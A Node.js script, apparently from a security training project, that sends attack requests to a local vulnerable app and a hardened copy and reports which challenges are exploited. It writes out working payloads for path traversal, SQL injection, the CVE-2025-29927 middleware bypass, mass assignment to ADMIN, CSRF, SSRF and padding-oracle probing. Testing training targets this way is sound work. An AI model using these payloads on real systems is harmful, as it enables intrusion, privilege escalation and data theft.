#!/usr/bin/env node
/**
 * Two-site exploit evidence. ONE script, run twice; only TARGET (and so the
 * port) changes:
 *
 *   TARGET=oopssec node scripts/attacks/evidence.mjs   # the local OopsSec copy (:3211)
 *   TARGET=realsec node scripts/attacks/evidence.mjs   # RealSec (:3210, default)
 *
 * For each HTTP-drivable OopsSec challenge it sends the challenge's attack
 * request and reads the response. It decides EXPLOITED vs BLOCKED from the
 * response and prints a short proof: on OopsSec the returned flag / leaked
 * data / ADMIN role / injected row; on RealSec the blocking status. It only
 * sends requests and reads responses — no new offensive tooling — which is
 * fine against the local, localhost-only training app. TARGET_URL's localhost
 * guard lives in lib.mjs. Nothing here contains an OSS{...} literal; flags come
 * only from OopsSec's own responses.
 *
 * Challenges that cannot be driven over HTTP on this install (36 supply chain,
 * 37 rules file, 38 React2Shell) are not probed here; see the scorecard.
 */
import { IS_OOPSSEC, TARGET, TARGET_URL, http } from "./lib.mjs";

const FLAG = /OSS\{[^}]{0,80}\}/;
const clip = (s, n = 160) => (s ?? "").replace(/\s+/g, " ").trim().slice(0, n);

/**
 * Each probe sends its request(s) and returns { exploited, proof }.
 * `exploited` means the attack achieved its goal on this target.
 */
const PROBES = [
  {
    n: 4,
    name: "Exposed .git repository",
    async run() {
      const res = await http("/.git/config");
      const body = await res.text();
      const git = /\[core\]|repositoryformatversion/.test(body);
      return {
        exploited: res.status === 200 && git,
        proof: res.status === 200 && git ? `200, git config served: ${clip(body, 60)}` : `status ${res.status}, no git data`,
      };
    },
  },
  {
    n: 5,
    name: "Exposed MCP config",
    async run() {
      const res = await http("/.mcp.json");
      const body = await res.text();
      const token = body.match(/\b(hf_[A-Za-z0-9]{6})[A-Za-z0-9]+/);
      const served = res.status === 200 && /mcpServers/.test(body);
      return {
        exploited: served,
        // Redact any leaked token to a short prefix; never store the full value.
        proof: served ? `200, MCP config served with a credential (${token ? token[1] + "…" : "token"})` : `status ${res.status}, not served`,
      };
    },
  },
  {
    n: 10,
    name: "Path traversal (documents / files API)",
    async run() {
      const res = await http(`/api/files?file=${encodeURIComponent("../flag.txt")}`);
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `200, file read returned ${flag[0]}` : `status ${res.status}, refused`,
      };
    },
  },
  {
    n: 12,
    name: "Mass assignment (self-grant ADMIN at sign-up)",
    async run() {
      const res = await http("/api/auth/signup", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: `evidence-${Date.now()}@example.com`, password: "a-long-unique-passphrase-91", role: "ADMIN" }),
      });
      const json = await res.json().catch(() => null);
      const role = json?.user?.role ?? json?.role;
      return {
        exploited: role === "ADMIN",
        proof: role === "ADMIN" ? `account created with role ADMIN` : `status ${res.status}, role not ADMIN (${role ?? "no account"})`,
      };
    },
  },
  {
    n: 13,
    name: "Middleware auth bypass (CVE-2025-29927)",
    async run() {
      const header = { "x-middleware-subrequest": "middleware:middleware:middleware:middleware:middleware" };
      const res = await http("/monitoring/internal-status", { headers: header });
      const body = await res.text();
      const flag = body.match(FLAG);
      return {
        exploited: res.status === 200 && Boolean(flag),
        proof: flag ? `200 via x-middleware-subrequest, page returned ${flag[0]}` : `status ${res.status}, page not opened`,
      };
    },
  },
  {
    n: 15,
    name: "Stored XSS / CSP",
    async run() {
      const file = await http("/xss-flag.txt");
      const fileBody = await file.text();
      const flag = fileBody.match(FLAG);
      const page = await http("/");
      const csp = page.headers.get("content-security-policy") ?? "";
      const hasCsp = /object-src 'none'/.test(csp) && /frame-ancestors 'none'/.test(csp);
      // Exploited on a site that serves the flag file AND ships no blocking CSP.
      const exploited = file.status === 200 && Boolean(flag) && !hasCsp;
      return {
        exploited,
        proof: exploited
          ? `/xss-flag.txt → ${flag[0]}; no object-src/frame-ancestors CSP`
          : `xss-flag.txt ${file.status}; CSP present: ${hasCsp}`,
      };
    },
  },
  {
    n: 17,
    name: "CSRF (cross-site state change)",
    async run() {
      const res = await http("/api/tracking", {
        method: "POST",
        headers: { "content-type": "application/json", origin: "https://evil.example" },
        body: JSON.stringify({ path: "/" }),
      });
      return {
        exploited: res.status === 200,
        proof: res.status === 200 ? `cross-site POST accepted (200, no CSRF token)` : `status ${res.status}, refused`,
      };
    },
  },
  {
    n: 20,
    name: "Product search SQL injection",
    async run() {
      const marker = "INJECTED-ROW-7f3a";
      const union = `zzqq' UNION SELECT 'inj','${marker}','x',0,'' --`;
      const res = await http(`/api/products/search?q=${encodeURIComponent(union)}`);
      const body = await res.text();
      const injected = new RegExp(`"${marker}"`).test(body);
      const err = await (await http(`/api/products/search?q=${encodeURIComponent("a'b")}`)).text();
      const sqlErr = /queryRawUnsafe|syntax error|unrecognized token/i.test(err);
      return {
        exploited: injected || sqlErr,
        proof: injected ? `UNION returned a crafted row (name="${marker}")` : sqlErr ? `a quote raised a raw-SQL error` : `no injected row, no SQL error`,
      };
    },
  },
  {
    n: 21,
    name: "X-Forwarded-For SQL injection",
    async run() {
      const res = await http("/api/tracking", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "203.0.113.9'" },
        body: JSON.stringify({ path: "/" }),
      });
      const body = await res.text();
      const sqlErr = /queryRawUnsafe|syntax error|unrecognized token/i.test(body);
      const flag = body.match(FLAG);
      return {
        exploited: sqlErr || Boolean(flag),
        proof: flag ? `header injection returned ${flag[0]}` : sqlErr ? `a quote in X-Forwarded-For raised a raw-SQL error` : `status ${res.status}, no SQL error`,
      };
    },
  },
  {
    n: 28,
    name: "Insecure password reset (predictable token)",
    async run() {
      const res = await http("/api/auth/forgot-password", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: "alice@example.com" }),
      });
      const json = await res.json().catch(() => null);
      const seed = json && ("requestedAt" in json ? "requestedAt" : "timestamp" in json ? "timestamp" : "token" in json ? "token" : null);
      return {
        exploited: Boolean(seed),
        proof: seed ? `response leaks "${seed}" (the value the MD5 reset token is derived from)` : `status ${res.status}, no token-seed disclosed`,
      };
    },
  },
  {
    n: 29,
    name: "SSRF (support screenshot fetch)",
    async run() {
      const res = await http("/api/support", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ email: "a@b.co", title: "t", description: "d", screenshotUrl: `${TARGET_URL}/internal` }),
      });
      const body = await res.text();
      const flag = body.match(FLAG);
      const content = await res.json().catch(() => null);
      const fetched = Boolean(content?.data?.screenshotContent);
      return {
        exploited: Boolean(flag) || fetched,
        proof: flag ? `server fetched the internal URL and returned ${flag[0]}` : fetched ? `server fetched the internal URL and returned its body` : `status ${res.status}, URL not fetched`,
      };
    },
  },
  {
    n: 32,
    name: "AES-CBC padding oracle (share tokens)",
    async run() {
      const answers = new Set();
      const statuses = new Set();
      for (const token of ["a".repeat(64), "0".repeat(64), "f".repeat(63) + "e", "not-hex", "A".repeat(64), "%00", "a".repeat(32)]) {
        const res = await http(`/api/documents/share?token=${encodeURIComponent(token)}`);
        answers.add(`${res.status} ${(await res.text()).slice(0, 40)}`);
        statuses.add(res.status);
      }
      // An oracle gives different answers for malformed tokens; a hash lookup gives one.
      return {
        exploited: answers.size > 1,
        proof: answers.size > 1 ? `${answers.size} distinguishable answers to malformed tokens (statuses ${[...statuses].join(",")})` : `one indistinguishable answer (status ${[...statuses].join(",")})`,
      };
    },
  },
];

const label = IS_OOPSSEC ? "OopsSec" : "RealSec";
console.log(`# Exploit evidence — TARGET=${TARGET} (${label}) at ${TARGET_URL}\n`);
const rows = [];
for (const p of PROBES) {
  let r;
  try {
    r = await p.run();
  } catch (err) {
    r = { exploited: false, proof: `request error: ${clip(err.message, 80)}` };
  }
  rows.push({ n: p.n, name: p.name, ...r });
  const verdict = r.exploited ? "EXPLOITED" : "BLOCKED";
  console.log(`#${String(p.n).padStart(2)} ${verdict.padEnd(9)} ${p.name}\n          ${r.proof}`);
}
const exploited = rows.filter((r) => r.exploited).length;
console.log(`\n${label}: ${exploited}/${rows.length} exploited, ${rows.length - exploited} blocked.`);
console.log("JSON " + JSON.stringify(rows));
